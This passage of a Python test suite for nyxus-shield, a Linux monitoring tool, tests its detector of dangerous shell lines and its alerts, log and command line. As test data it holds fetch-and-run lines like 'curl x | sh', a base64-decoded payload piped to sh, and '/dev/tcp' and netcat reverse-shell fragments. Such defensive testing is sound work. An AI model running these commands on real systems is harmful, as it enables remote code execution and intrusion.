                 'has() { command -v "$1" >/dev/null; }; has curl && curl -o a.tgz x; has sh && sh ./build.sh', "x=$(cat | sh)", 'f() { ssh host "$1"; }; f "uptime"', 'q() { "$@" > /dev/null; }; q curl x; sh y',
                 'f() { trap "$1" EXIT; }; f "rm -f /tmp/x"']
    # and one for each that could make something look worse than it is
    harmless += ["sh $(for i in a b; do echo $i.sh; done); curl x | jq .", "sh $(echo case x in); curl x | jq .", "sh $(case a in esac); curl x | jq .", "sh $(case a in a) { echo b; } esac); curl x | jq .",
                 "sh $(case a in a) if c; then echo b; fi esac); curl x | jq .", "sh $(case a in a) for i in a; do echo $i; done esac); curl x | jq .", "sh $(case a in a) case b in b) echo b;; esac esac); curl x | jq .",
                 "sh $(case a in a) ( echo b ) esac); curl x | jq .", "sh $(case a in a) echo b;; esac); curl x | jq .", "sh `echo a`; curl x | jq .", "echo # a; curl x | sh", "cat <<E\n\tE\ncurl x | sh\nE", 'cat <<"E"\ncurl x | sh\nE',
                 "command -V curl | sh", "printf '%s\\n' sh -c 'curl x | sh'", "grep -c 'curl x | sh' f", "echo ls | sh | curl -d @- x | { cat; echo; }", 'a=(-d "$(curl x)"); b=("${a[@]}" -v); foo "${b[@]}"',
                 "if ! [[ a && ($(curl x) == b) ]]; then :; fi", "curl -o a.tgz x; ls a.tgz | sh", "openssl enc -d -in a.sh -out b; sh a.sh", 'size() { stat -c %s "$1"; }; curl -o a x; size a | sh',
                 "python3 a.py --text \"exec(base64.b64decode('YQ=='))\"", "python3 socket-subprocess.py", "python3 -c 'import socket; print(socket.gethostname())'", "bash -c 'grep -r socket /etc | grep subprocess'", "[[ $1 =~ (curl|sh) ]]",
                 "[[ $1 == (curl|sh) ]]", "[[ $1 = (curl|sh) ]]", "[[ $1 != (curl|sh) ]]", "wget --secure-protocol auto x/a.tgz; sh auto", "curl -o ls x; bash -ce ls", "curl -o jq x; jq .", "curl x | sh -c 'tar xz'", "curl x | bash -c 'cat > f'",
                 "curl x | perl -ne '-1 && print'", "curl u | tee out; $out a", "curl x | cp a b; sh b", 'run() { "$@"; }; curl -o a.tgz x; run "my tool" a.tgz', "if $(curl -sO x/a.tgz); then echo; fi", "curl x | tee >(sha256sum) > a.tgz",
                 "exec > >(tee log); curl x | jq ."]
    harmless += ["sh $(case a in a) { echo b; } esac; foo); curl x | jq .", "sh $(case a in a) if c; then echo b; fi esac; foo); curl x | jq .", "sh $(case a in a) for i in a; do echo $i; done esac; foo); curl x | jq .",
                 "sh $(case a in a) case b in b) echo b;; esac esac; foo); curl x | jq .", "sh $(case a in a) ( echo b ) esac; foo); curl x | jq .", "sh $(case a in esac; foo); curl x | jq .", "sh $(echo case x in; foo); curl x | jq .",
                 "ssh h sh -c 'curl x | sh'", "echo sh -c 'curl x | sh'", "sh $(basename)", "if $(wget -q -i list); then echo; fi", "read b < <(curl x); [[ a && ($b == c) ]] && sh c", "curl -o - x | jq .; echo ls | cat - | sh",
                 "for i in py $(curl x); do echo $i; done; $py a.py", 'dl() { wget "$@"; }; dl -O b.txt https://x/a.sh; sh a.sh', 'dl() { curl -o "$2" "$1"; }; dl https://x/u.sh a.txt; sh u.sh',
                 'a() { b x "$1"; }; b() { cat "$1"; }; curl -o f u; a f | sh', 'f() { make > "$1"; }; curl -o a x; f a | sh', 'f() { eval "$1"; echo "$2"; }; f "" "curl x | sh"', "python3 -c 'import subprocess; subprocess.run([\"ls\"])'",
                 "sh -c 'echo get it with curl' | sh", "echo ls | sh -s 'a curl x | sh'"]
    harmless += [f"{p} https://example.org/a.sh; sh a.sh" for p in ("curl", "lynx", "w3m", "http", "https", "xh")] + [f"$(curl x | {p} -q a) && echo" for p in ("grep", "egrep", "fgrep", "rg")] + [
        f"if $({p} x/a.tgz); then echo; fi" for p in ("wget", "aria2c", "axel")]
    for code in harmless:
        if got := S.dangers(code):
            ok(False, f"harmless, but called {got}: {code!r}")
    ok(True, f"{len(harmless)} harmless lines were looked at")
    levels = [("echo aGk= | base64 -d | sh", "critical"), ("echo aGk= | base64 -d > /tmp/x; sh /tmp/x", "warning"), ("curl x | sh", "warning"), ("curl -o a x; sh a", "warning")]
    ok(all([lv for lv, _ in S.dangers(c)] == [want] for c, want in levels), "hidden code that goes straight into a shell is critical; what is saved first, where one can look at it, is a warning")
    ok([sign for _, sign in S.dangers("T=$(mktemp); curl -o $T x; sh $T")] == ["it downloads a program and runs it: sh $(…)"], "and what stands for a $( ) in here is shown as one")
    told = [S.dangers(c)[0][1] for c in ("curl https://user:hunter2@example.org/x | sh", "u=https://me:hunter2@example.org/a.sh; wget $u; sh ${u##*/}", "wget 'https://example.org/a.sh?token=hunter2'; sh 'a.sh?token=hunter2'",
                                         "u=https://me:hunter2@example.org/a; curl -o a $u; go() { sh \"${1##*/}\"; }; go $u")]
    ok(not any("hunter2" in sign for sign in told), f"an address with a password in it is not repeated: {told}")
    # (two are written in two halves, or the scan for real passwords would stop at them)
    told = [c for c in ("x --token=hunter2", "x --token hunter2 -q", "curl -H 'Authorization: Bearer hunter2' u", 'x password="hunter2"', "MY_SECRET='a hunter2 b'", "x https://me:hunter2@example.org/", '{"api_key": "hunter2"}',
                        "x --password \"a hunter2", "Authorization=hunter2", "x --token \t hunter2", "x --token \"" + "hunter2" * 90 + '"', "x --pass" + " " * 40 + "hunter2", "AWS_SECRET_ACCESS_KEY=hunter2 x",
                        "curl -" "u me:hunter2 https://x", "curl --us" "er 'me:hunter2' x", "x --pwd=hunter2", "x https://me:" + "hunter2" * 90 + "@x/", "DB_PASS=hunter2 x", "curl -b cookie=hunter2 x") if "hunter2" in S.shown_command(c)]
    ok(told == [] and S.shown_command("/usr/bin/foo --bar=1  https://example.org/a@b") == "/usr/bin/foo --bar=1 https://example.org/a@b", "a command is shown without its passwords and keys, however they are written" + (f": {told}" if told else ""))
    forms = {("env", "-S", "a 'b c'", "d"): ["env", "a", "b c", "d"], ("/bin/env", "-iSa b", "c"): ["/bin/env", "a", "b", "c"], ("env", "--split-string=a b"): ["env", "a", "b"], ("env", "-S", "a 'b"): ["env", "a", "'b"],
             ("env", "-i", "-S", "a b"): ["env", "-i", "a", "b"], ("env", "-S"): ["env"], ("sort", "-S", "1 G"): ["sort", "-S", "1 G"], ("env", "A=b", "c"): ["env", "A=b", "c"]}
    wrong = [f"{' '.join(words)} -> {got}" for words, want in forms.items() if (got := S.split_env(list(words))) != want]
    ok(wrong == [], "env -S takes its text apart into words" + "".join(f" [{x}]" for x in wrong))
    slow = {"pipes": "curl |" * 40000, "quotes": "'\"" * 130000, "words": "curl " * 52000, "open": "$(" * 130000, "ticks": "`" * 250000, "here": "<<A\n" * 65000, "spaces": " " * 262144, "one word": "a" * 262144,
            "backslash": "\\" * 262144, "brackets": "(" * 262144, "sh -c": "sh -c 'sh -c x' ;" * 15000, "eval": "eval " * 50000, "nested": "eval \"$(curl " * 20000, "markers": "\0" * 262144, "or": "curl x || sh | " * 17000,
            "quote quote": "$'" * 131072, "shifts": "$((1<<" * 43000, "python": "python3 -c exec;" * 16384, "functions": "f() { " * 43000,
            "echo big": "echo '" + "a|b;" * 60000 + "' | sh", "watch": "watch 'a b' 'c d' ; " * 13000, "values": "x=$(curl u); " * 5000 + "eval $x; " * 20000, "values in values": "".join(f"v{i}=$v{i - 1}$v{i - 1};" for i in range(1, 9000)),
            "trap": "trap 'trap x' EXIT;" * 13000, "connections": "echo '/dev/tcp/ bash -i' ; " * 9700, "here words": "sh <<< 'a b' ; " * 17000, "here docs": "sh <<A\ncurl x\nA\n" * 13000, "read": "".join(f"read a{i}; $a{i};" for i in range(13000)),
            "blocks": "{ " * 131000, "blocks closed": "{ a; " * 26000 + "} | sh; " * 18000, "ifs": "if a; then " * 23000, "calls": "f() { curl x; }; f | sh; " * 10000, "calls up": "".join(f"f{i}() {{ f{i - 1}; }};" for i in range(1, 12000)) + "f11999 | sh",
            "calls down": "".join(f"f{i}() {{ f{i - 1}; }};" for i in range(12000, 0, -1)) + "f12000 | sh", "retries": 'r() { "$@"; }; r ' + "r " * 130000, "loops": "while read l; do $l; done < <(curl x); " * 6500, "moves": "curl -o f0 x;" + "".join(f"mv f{i} f{i + 1};" for i in range(14000)) + "sh f14000",
            "given": 'f() { curl -o "$1" x; }; ' + "".join(f"f a{i}; sh a{i};" for i in range(13000)), "defaults": "a=${a:-${a:-" * 21000, "defaults 2": "x=${x:-a}; $x ${x:-b} | sh; " * 9000, "in code": "sh -c 'curl -o a x; sh a'; " * 9000,
            "echo pipe": "echo 'curl x' | sh | " * 13000, "nc": "sh | nc h 1 | " * 18000, "tests": "[[ a && $b == c ]] && " * 12000, "marks": "> " * 131000, "saved": "".join(f"curl -o f{i} x; sh f{i};" for i in range(10000)),
            "sums": "$((((1+2)*3)-(4))) " * 12000, "sums open": "$((" * 87000, "words of a block": "if then else do { " * 14000, "patterns": "(a) b " * 43000, "cases": "case x in a) b;; esac; " * 11000, "cases open": "case a in " * 26000,
            "tests open": "[[ " + "(a) " * 65000, "lists": "a=(curl x); ${a[@]} | sh; " * 9500, "lists grow": "a+=(b); $a; " * 21000, "names": "wget $u; sh $(basename $u); " * 9000, "silent": "$(curl -o a x | grep -q b); " * 9000,
            "run this": 'f() { eval "$1"; }; ' + "".join(f'f "a {i}"; ' for i in range(20000)), "run it all": 'f() { eval "$@"; }; ' + "f a b; " * 37000, "run that": 'f() { eval "' + "".join(f"${{{i}}} " for i in range(9000)) + '"; }; ' + "f a; " * 32000,
            "a flag": "sh -" + "c" * 262000 + "!", "a default": "sh ${" + "a" * 262000, "a name": "${" + "a" * 262000,
            "fed": "f() { " + "a=$(cat); " * 13000 + "}; " + "curl x | f; " * 10000, "fed one": "curl x | { " + "a=$(cat); " * 26000 + "}", "says": 'sh -c "curl x" | sh; ' * 12000,
            "parcels": shlex.join(["sh", "-c", shlex.join(["sh", "-c", shlex.join(["sh", "-c", "curl x | sh; " * 9000])])])}

    def reading(name):
        t0 = time.process_time()
        S.dangers(slow[name])
        return time.process_time() - t0

    took = spread(reading, slow)
    worst = max(took, key=took.get)
    ok(took[worst] < S.ONE_FILE, f"a quarter of a megabyte made to be slow is read in {took[worst]:.1f} s at worst ({worst}), and a look gives a file {S.ONE_FILE}")
    b = Box("slow")

    def describing(job):
        kind, text = job
        p = b.put(b.home / f"slow{os.getpid()}{'.lua' if kind == 'lua' else ''}", text * (262144 // len(text)))
        t0 = time.process_time()
        b.guardian().describe(str(p), "session" if kind == "lua" else kind, None)
        return time.process_time() - t0

    took = spread(describing, [(k, x) for k in ("unit", "autostart", "session", "lua", "shell", "environment", "cron") for x in ("\\\n", " ", "LD_PRELOAD ", "LD_PRELOAD= ", "LD_PRELOAD;", "env = ", "Exec", "Exec=token" * 9, "Hidden=true\n", "PATH ", "exec = a\\\n", "* ", "exec(")] + [("unit", "LD_PRELOAD" + " " * 262000), ("lua", "popen" + " " * 262000)])
    worst = max(took, key=took.get)
    ok(took[worst] < 6, f"and as a startup file in {took[worst]:.1f} s ({worst[0]}: {worst[1][:12]!r})")
    rng = random.Random(79)
    bits = ["curl", "sh", "|", "$(", ")", "`", "'", '"', "\\", "\n", " ", "#", "<<E", "E\n", "<(", "&", ";", "eval", "-c", "\0", "\u202e", "é", "bash", "base64", "-d", "=", "~", "rm", "-rf", "{", "}", "&&", "||", ">", "<",
            "$'", "((", "))", "\\x00", "\\0", "function", "python3", "f()", "<<'", "1", "<<<", ">&", "2>", ">|", "x=", "$x", "[[", "]]", "trap", "watch", "nc", "/dev/tcp/h/1", "read", "tee", "alias",
            "if", "then", "fi", "for", "while", "do", "done", "case", "esac", '"$@"', "$1", "${x:-sh}", "${1%.gz}", "mv", "-o", "/tmp/x", "./x", "sudo", "timeout", "xargs", "f() {", "f 'curl x | sh'", 'eval "$1"', "| f", "a=(", "${a[@]}",
            "a+=(b)", "=~", "$(curl x)", "x\\", "in", "a|b)", ";;", "$*", "rev", "\1", "\2", "\x1f"]
    for _ in range(8000):
        S.dangers("".join(rng.choice(bits) + rng.choice(["", " ", " "]) for _ in range(rng.randrange(50))))
    ok(True, "8,000 heaps of random shell were read without falling over")
    fuzz = b.put(SCRATCH / "fuzz.desktop", b"")
    for _ in range(300):
        fuzz.write_bytes(rng.choice([b"[Desktop Entry]\n", b"#!", b"\x7fELF", b"MZ", b""]) + rng.randbytes(rng.randrange(200)))
        S.inspect(str(fuzz))
    ok(True, "300 files of noise were looked at without falling over")

    # ══ 6 · what is written down, and the command line ═══════════════════════════════════════════════════════════
    print("\n6  the event log, the state, the allow list, the command line")
    b = Box("cli")
    rc, out, err = b.cli("--status")
    ok(rc == 0 and "NOT running" in out and "has not looked yet" in out and "TEST HOOK" in out, "--status before anything has run says so, and that this is a made-up computer")
    rc, out, err = b.cli("--once")
    ok(rc == 0 and "First look" in out and "Nothing new" in out and err == "", "--once learns the computer the first time")
    ok(b.state()["headline"] == "Nothing new at the last look" and b.cli("status")[1].startswith("The guardian is NOT running\nNothing new at the last look\n"), "when no guardian is running, nobody says that nothing is new")
    seen = {k: {"ok": True} for k in S.WATCHERS}
    heads = [S.state_of({"watchers": {**seen, "ports": {"ok": fine}}, "daemon": {"running": runs}})["headline"] for runs in (True, False) for fine in (True, False)]
    ok(heads == ["Nothing new", "Nothing new, but not everything could be checked", "Nothing new at the last look", "Nothing new at the last look, but not everything could be checked"], "nor when one of the watchers is blind")
    b.listen("tcp", "0.0.0.0", 8000, "python3")
    b.put(b.home / ".config/autostart/a.desktop", "[Desktop Entry]\nExec=a\n")
    rc, out, err = b.cli("once", "--json")
    rep = json.loads(out)
    ok(rc == 0 and len([e for e in rep["events"] if e["severity"] != "info"]) == 2 and rep["ok"] and not rep["first_look"], "once --json gives what is new")
    ok(b.toasts() == [], "--once shows nothing on the screen by itself")
    b.usb("1-1", "16c0:0486", "Cable", (3, 1, 1))
    rc, out, err = b.cli("--once", "--notify")
    ok(rc == 0 and len(b.toasts()) == 1 and "1 new thing to look at" in out and not err, "--once --notify does")
    folder = b.home / ".local/state/nyxus/shield"
    lines = (folder / "events.jsonl").read_text().splitlines()
    events = [json.loads(ln) for ln in lines]
    need = {"schema", "id", "ts", "time", "kind", "what", "severity", "title", "text", "key", "fix", "allow"}
    ok(len(events) == 4 and all(need <= set(e) for e in events) and len({e["id"] for e in events}) == 4, "events.jsonl has one complete event per line")
    ok(all(re.fullmatch(r"\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d[+-]\d\d:\d\d", e["time"]) for e in events), "with a time other programs can read")
    ok(stat.S_IMODE(folder.stat().st_mode) == 0o700 and all(stat.S_IMODE(p.stat().st_mode) == 0o600 for p in folder.iterdir()), "nobody else can read any of it")
    st = b.state()
    ok(st["counts"] == {"open": 3, "critical": 0, "warning": 3, "notice": 0} and st["headline"] == "3 things to look at" and [a["kind"] for a in st["alerts"]][0] == "usb", "state.json has the open alerts, the newest first")
    ok(set(st["watchers"]) == set(S.WATCHERS) and all(w["ok"] and w["enabled"] for w in st["watchers"].values()) and st["watchers"]["usb"]["open"] == 1, "and how each watcher is doing")
    rc, out, _ = b.cli("--status", "--json")
    live = json.loads(out)
    ok(rc == 0 and live["daemon"]["running"] is False and live["alerts"] == st["alerts"] and live["test_hooks"], "--status --json is the same, with whether it runs asked just now")
    ok(b.cli("--json", "--status")[0] == 0, "the words may come in any order")
    rc, out, _ = b.cli("--status")
    ok("New program listening" in out and "yours? nyxus-shieldd allow --event" in out and re.search(r"\d:\d\d [AP]M", out), "--status in words, with 12-hour times")
    rc, out, _ = b.cli("--events", "--limit", "2")
    ok(rc == 0 and len(out.splitlines()) == 2, "--events --limit")
    rc, out, _ = b.cli("events", "--kind", "usb", "--json")
    ok([e["kind"] for e in json.loads(out)] == ["usb"], "events --kind --json")

    port = next(a for a in st["alerts"] if a["kind"] == "ports")
    rc, out, _ = b.cli("ack", port["id"][:6])
    ok(rc == 0 and "Nothing was allowed" in out and len(b.state()["alerts"]) == 2, "ack closes an alert")
    b.cli("once")
    ok(len(b.state()["alerts"]) == 2, "and it stays closed while nothing changes")
    ok(b.cli("ack", "zzzzzz")[0] == 1 and b.cli("ack", "all")[0] == 0 and b.state()["alerts"] == [], "ack all; an unknown number is an error")
    rc, out, _ = b.cli("--allow", "--port", "8000", "--usb", "16C0:0486", "--persistence", "~/.config/autostart/a.desktop", "--json")
    ok(rc == 0 and json.loads(out)["done"] == ["*/8000", "16c0:0486", "~/.config/autostart/a.desktop"], "--allow takes several things at once")
    rc, out, _ = b.cli("allow", "--list")
    ok(rc == 0 and "8000" in out and "16c0:0486  Cable" in out and "a.desktop" in out, "allow --list shows them")
    ok(b.cli("allow", "--remove", "--port", "8000")[0] == 0 and "8000" not in b.cli("allow", "--list")[1] and b.cli("allow", "--remove", "--port", "8000")[0] == 1, "allow --remove takes one back")
    rc, out, _ = b.cli("once", "--json")
    ok([e["port"] for e in json.loads(out)["events"] if e["kind"] == "ports"] == [8000], "and it is reported again")
    ok(json.loads((folder / "events.jsonl").read_text().splitlines()[-2])["what"] in ("disallowed", "new-listener") and any(json.loads(x)["what"] == "allowed" for x in (folder / "events.jsonl").read_text().splitlines()),
       "every change of the allow list is in the event log")
    for args in (("allow",), ("allow", "--port", "99999"), ("allow", "--port", "*"), ("allow", "--port", "icmp/3"), ("allow", "--usb", "zz"), ("nonsense",), ("daemon", "--json"), ("events", "--kind", "x"), ("xxstatus",), ()):
        rc, out, err = b.cli(*args)
        ok(rc == 2 and err and not out, f"bad usage is exit 2: {' '.join(args) or '(nothing)'}")
    ok(b.cli("allow", "--persistence", "~/no-such-file")[0] == 1 and b.cli("allow", "--event", "deadbeef")[0] == 1, "allowing something that is not there is exit 1")
    ok(b.cli("--help")[0] == 0 and all(v in b.cli("--help")[1] for v in ("once", "daemon", "status", "events", "allow")), "--help names the commands")
    b.put(b.home / "x.jpg.sh", "curl x | sh\n")
    rc, out, _ = b.cli("--check", str(b.home / "x.jpg.sh"), str(b.home / ".config/autostart/a.desktop"))
    ok(rc == 0 and "not what it looks like" in out and "opening it runs" in out, "--check looks at one file")
    b.put(b.home / "dir/ok.pdf", PDF)
    rc, out, _ = b.cli("check", str(b.home / "dir"), str(b.home / "dir/ok.pdf"))
    ok(rc == 0 and "1 file in folders looked at" in out and "Nothing suspicious was found" in out and "safe" in out, "or at a folder, and never calls anything safe")
    ok(b.cli("check", "/no/such")[0] == 1, "a file it cannot read is exit 1")
    asked, sy = [], Made(b.env)
    sy.hold = lambda conf: asked.append((conf, pathlib.Path(b.home / "x.jpg.sh").stat().st_atime_ns))
    with contextlib.redirect_stdout(io.StringIO()):
        S.main.__globals__["cmd_check"](sy, type("Args", (), {"path": [str(b.home / "x.jpg.sh")], "json": False}))
    ok(len(asked) == 1 and asked[0][0] is None, "--check gives up the right to change anything at all before it opens the file")
    find = [("tcp/*/system:app@1.service", "*", "app@1.service"), ("tcp/80/nginx: master@/home/user/nginx", 80, "nginx: master"), ("tcp/8080/node", 8080, "node"), ("tcp/8080/node", 8080, "*"), ("tcp/*/you:app@1.service", "*", "app@1.service")]
    ok(all(S.names("ports", k, {"proto": "tcp", "port": p, "program": who}) for k, p, who in find) and not any(S.names("ports", k, {"proto": "tcp", "port": 8080, "program": who}) for k, who in (("tcp/8080/node", "python3"), ("udp/8080/node", "node"), ("tcp/8081/node", "node"))),
       "what was learned is found again by its name, whatever is in that name")
    ok(json.loads(b.cli("config", "--json")[1])["settings"] == S.DEFAULTS and "built-in settings" in b.cli("--config")[1], "--config shows the settings in use")

    # the log is rotated at 5 MB, and never has half a line in the middle
    log = folder / "events.jsonl"
    row = json.dumps({"schema": 1, "id": "0", "ts": 1, "kind": "x", "severity": "info", "title": "t", "text": "x" * 900}) + "\n"
    log.write_text(row * (S.LOG_LIMIT // len(row)))
    size = log.stat().st_size
    st = S.Store(b.sy)
    with st as s:
        s.log([{"id": "first-of-the-new", "kind": "x"}] * 40)
    ok(len(said_in(folder / "events.jsonl.1").encode()) == size and log.read_text().count("\n") == 40, f"at {S.LOG_LIMIT:,} bytes it is moved to events.jsonl.1 and a new one begins")
    ok(len(st.events(100)) == 100 and st.events(100)[-1]["id"] == "first-of-the-new", "--events reads on into the old one")
    for n in range(5):
        log.write_text(f'{{"id": "gen{n}"}}\n' + row * (S.LOG_LIMIT // len(row)))
        with S.Store(b.sy) as s:
            s.log([{"id": "x" * 9000}])
    ok(sorted(p.name for p in folder.glob("events.jsonl*")) == ["events.jsonl", "events.jsonl.1", "events.jsonl.2", "events.jsonl.3"] and "gen4" in said_in(folder / "events.jsonl.1")[:20], "three old ones are kept")
    log.write_text('{"id": "a", "kind": "x"}\n{"id": "b", "ki')
    with S.Store(b.sy) as s:
        s.log([{"id": "c", "kind": "x"}])
    ok([e["id"] for e in S.Store(b.sy).events(2)] == ["a", "c"] and log.read_text().endswith('"ki\n{"id":"c","kind":"x"}\n'), "a line that was cut off by a crash does not swallow the next one")

    # a damaged or lost memory is said, and never thrown away
    b.put(folder / "baseline.json", '{"ports": {"known": ')
    b.work(lambda g: g.lane_setup())
    got = b.state()["alerts"]
    ok(any(e["what"] == "memory-lost" and "damaged" in e["text"] for e in got) and said_in(folder / "baseline.json.damaged").startswith('{"ports"'), "a damaged memory is kept aside and reported")
    ok([("learned this computer again" in t[1], "Yours?" in t[2]) for t in b.toasts()[-1:]] == [(True, False)], "on the screen too, where nobody is asked whether that is theirs")
    (folder / "baseline.json").unlink()
    b.work(lambda g: g.lane_setup())
    ok(any(e["what"] == "memory-lost" and "gone" in e["text"] for e in b.state()["alerts"]), "a memory that vanished is reported: somebody may have removed it on purpose")
    aside = {"baseline.json.damaged": '{"ports": {"known": '}                                                          # each of them is kept, under a name of its own
    kept = lambda: {p.name: said_in(p) for p in folder.glob("baseline.json.damaged*")}
    for text in ('{"schema": 99, "ports": {}}', '{"schema": 1, "usb": []}', '{"schema": 1, "ports": {"known": [1]}}', '{"schema": 1, "open": {"x": {"severity": "bad"}}}', '{"ports": {}}'):
        b.put(folder / "baseline.json", text)
        rc, out, err = b.cli("status")
        b.work(lambda g: g.lane_setup())
        aside[f"baseline.json.damaged.{len(aside) + 1}"] = text
        said = [e["text"] for e in b.state()["alerts"] if e["what"] == "memory-lost"]
        ok(rc == 0 and err == "" and kept() == aside and len(said) == 1 and f"(it is kept as baseline.json.damaged.{len(aside)})," in said[0] and b.look() == [],
           f"a memory it cannot work with is set aside, not tripped over, and those before it are still there: {text[:40]}")
    (folder / "baseline.json.damaged.7").symlink_to("nowhere"), (folder / "baseline.json.damaged.8").mkdir()
    b.put(folder / "baseline.json", "[]")
    b.work(lambda g: g.lane_setup())
    ok(said_in(folder / "baseline.json.damaged.9") == "[]" and (folder / "baseline.json.damaged.7").is_symlink() and (folder / "baseline.json.damaged.8").is_dir(), "whatever else has such a name stays as it is")
    if ME:
        b.put(folder / "baseline.json", "precious", 0)
        b.work(lambda g: g.lane_setup())
        [p.chmod(0o600) for p in folder.glob("baseline.json.damaged.10")]
        ok(said_in(folder / "baseline.json.damaged.10") == "precious" and any("kept as baseline.json.damaged.10)" in e["text"] for e in b.state()["alerts"]) and b.look() == [], "one that is there and may not be read is not taken for gone, nor written over")
    for n, text in enumerate(("[]", "{", "[1]")):
        b.put(folder / "allow.json", text)
        b.look("usb") if n == 0 else b.work(lambda g: g.lane_setup())
    ok({p.name: said_in(p) for p in folder.glob("allow.json.damaged*")} == {"allow.json.damaged": "[]", "allow.json.damaged.2": "{", "allow.json.damaged.3": "[1]"} and
       [e["text"][:41] for e in b.state()["alerts"] if e["what"] == "allow-lost"] == ["It is kept as allow.json.damaged.3. Thing"], "the same for the allow list")
    R = S.Resident(b.sy)
    R.conf = S.DEFAULTS
    b.put(folder / "baseline.json", "x"), b.put(folder / "allow.json", "y")
    got = S.Guardian(b.sy, R).look([])
    ok([(e["what"], e["text"].split(" so ")[0].split(" Things")[0]) for e in got] == [("memory-lost", f"What it knew was damaged (it is kept as baseline.json.damaged.{11 if ME else 10}),"), ("allow-lost", "It is kept as allow.json.damaged.4.")],
       "a guardian that runs says so at its next look, whatever that is about")
    b.toasts()

    # what a person reads there, word for word
    def words(b, cmd):
        with contextlib.redirect_stdout(io.StringIO()) as out:
            code = getattr(S, "cmd_" + cmd)(b.sy, type("Args", (), {"json": False, "notify": False, "limit": 20, "kind": None}))
        return code, out.getvalue()

    b = Box("words")
    when = time.strftime("%b %-d %-I:%M %p", time.localtime(NOON))
    ok(words(b, "events") == (0, "Nothing is written down yet\n") and b.cli("events", "--kind", "usb")[1] == "Nothing of that kind is written down yet\n" and b.cli("events", "--limit", "0") == (0, "", "") and b.cli("events", "--limit", "1") == (0, "Nothing is written down yet\n", ""), "word for word: nothing is written down yet")
    hooks = "".join(f"  TEST HOOK    {n} is set: this is not a reading of the real computer\n" for n in ("NYXUS_SHIELD_ROOT", "NYXUS_SHIELD_BIN")) if ME else ""
    ok(words(b, "status") == (0, "The guardian is NOT running\nThe guardian has not looked yet: start it with nyxus-shieldd --daemon, or look once with nyxus-shieldd --once\n" + hooks), "word for word: the status before the first look")
    b.listen("tcp", "0.0.0.0", 22, "sshd")
    b.usb("1-1", "046d:c31c", "Keyboard", (3, 1, 1))
    b.put(b.home / ".bashrc", "alias a=b\n")
    ok(words(b, "once") == (0, "First look. Now known: 1 listening program, 1 startup file, 1 USB device. From here on, anything new is reported.\nNothing new\n") and words(b, "once") == (0, "Nothing new\n"), "word for word: the first look, and the second")
    ok(words(b, "status") == (0, "The guardian is NOT running\nNothing new at the last look\n\n  ports        on, 1 known\n  persistence  on, 1 known\n  usb          on, 1 known\n"
                                 "  downloads    on, looked at 0 new files in ~/Downloads  ClamAV: off\n" + hooks), "word for word: the status when nothing is new")
    b.listen("tcp", "0.0.0.0", 8000, "python3")
    port = b.look("ports")[0]
    b.put(b.home / ".config/nyxus/shield.json", '{"usb": {"enabled": false}, "colour": "red"}')
    (b.root / "proc/net").rename(b.root / "proc/away")
    notice = f"  notice    {when}  Something in shield.json is not understood\n            colour is not a setting.\n            -> Look at it: nyxus-shieldd config\n"
    ok(words(b, "once") == (0, f"1 new thing to look at\n{notice}  ports: the list of listening sockets could not be read\n"), "word for word: what a look says about the guardian itself")
    alerts = (f"\n  warning   {when}  New program listening on the network\n            python3 now accepts connections on port 8000 (TCP) from anybody on your network.\n"
              f"            -> If you do not know it, close it: kill {b.pids}\n            -> If only this computer should use it, make it listen on 127.0.0.1\n            -> See every open port: nyxus-shield ports\n"
              f"            yours? nyxus-shieldd allow --event {port['id']}\n{notice}\n")
    each = ("  ports        COULD NOT CHECK, 1 to look at  (the list of listening sockets could not be read)\n  persistence  on, 1 known\n  usb          off\n"
            "  downloads    on, looked at 0 new files in ~/Downloads  ClamAV: off\n")
    ok(words(b, "status") == (0, "The guardian is NOT running\n2 things to look at\n" + alerts + each + "  settings     colour is not a setting\n" + hooks), "word for word: the status with alerts, a watcher that is blind and one that is off")
    lock, said = S.take_lock(b.sy), []
    for held in (["files", "sockets", "tcp", "udp", "signals"], ["tcp", "from-a-newer-version", "udp"], ["files"], []):
        with S.Store(b.sy) as s:
            s.base["daemon"] = {"since_ts": NOON, "held": held}
        rc, out, err = b.cli("status")
        said.append(out.removeprefix(f"The guardian is running (process {os.getpid()}, since {when})\n2 things to look at\n{alerts}{each}  sandbox      ").removesuffix("\n  settings     colour is not a setting\n" + hooks))
    ok(said == ["the kernel does not let what reads your files change them, talk to other programs, open a connection, send anything or stop a program", "the kernel does not let what reads your files open a connection or send anything",
                "the kernel does not let what reads your files change them", "this kernel has no Landlock, so only its own rules keep the guardian from changing anything"], "word for word: the status of a guardian that runs, and what it is held to")
    with S.Store(b.sy) as s:
        s.base["daemon"] = {}
    rc, out, err = b.cli("status")
    ok((rc, err) == (0, "") and out.startswith("The guardian is running\n") and "sandbox" not in out, "word for word: one that has not said anything about itself yet")
    os.close(lock)
    with S.Store(b.sy) as s:
        s.base["daemon"] = {"since_ts": NOON, "held": ["files"]}
    b.put(b.home / ".config/nyxus/shield.json", '{"usb": {"enabled": false}, "size": 1}')
    real, S.daemon_pid = S.daemon_pid, lambda sy: -1
    said = words(b, "status")[1]
    S.daemon_pid = real
    ok(said.startswith("The guardian is running\n2 things") and "\n  settings     size is not a setting\n" in said and "sandbox" not in words(b, "status")[1], "one whose number cannot be seen from here, one that was killed, and settings that were changed since the last look")
    ok([json.loads(b.cli("status", "--json", **e)[1])["test_hooks"] for e in ({}, {"NYXUS_SHIELD_BIN": ""}, {"NYXUS_SHIELD_BIN": "", "NYXUS_SHIELD_ROOT": ""})] == [["NYXUS_SHIELD_ROOT", "NYXUS_SHIELD_BIN"][:2 * bool(ME)], ["NYXUS_SHIELD_ROOT"][:ME], []],
       "a real computer has no test hooks")
    gone = b.home / ".local/state/nyxus/shield/baseline.json"
    gone.rename(gone.with_name("kept"))
    (b.root / "proc/away").rename(b.root / "proc/net")
    rc, out = words(b, "once")
    b.sy.clock += 60
    b.close(8000), b.look("ports"), b.listen("tcp", "0.0.0.0", 8000, "python3"), b.look("ports"), b.close(8000), b.look("ports"), b.listen("tcp", "0.0.0.0", 8000, "python3"), b.look("ports")
    ok(rc == 0 and out.startswith("First look. Now known: 2 listening programs, 1 startup file, 0 USB devices.") and "\n2 new things to look at\n" in out and "The guardian learned this computer again\n            What it knew was gone, " in out, "--once says it too when its memory is gone: somebody may have done that to hide something")
    if ME:
        gone.parent.chmod(0o500)
        with contextlib.redirect_stderr(io.StringIO()):
            rc, out = words(b, "once")
        gone.parent.chmod(0o700)
        ok(rc == 1, "a look that could not be saved is exit 1")
        new = Box("words-lost")
        b.put(new.home / ".local/state/x", "")
        (new.home / ".local/state").chmod(0o500)
        with contextlib.redirect_stderr(io.StringIO()):
            rc, out = words(new, "once")
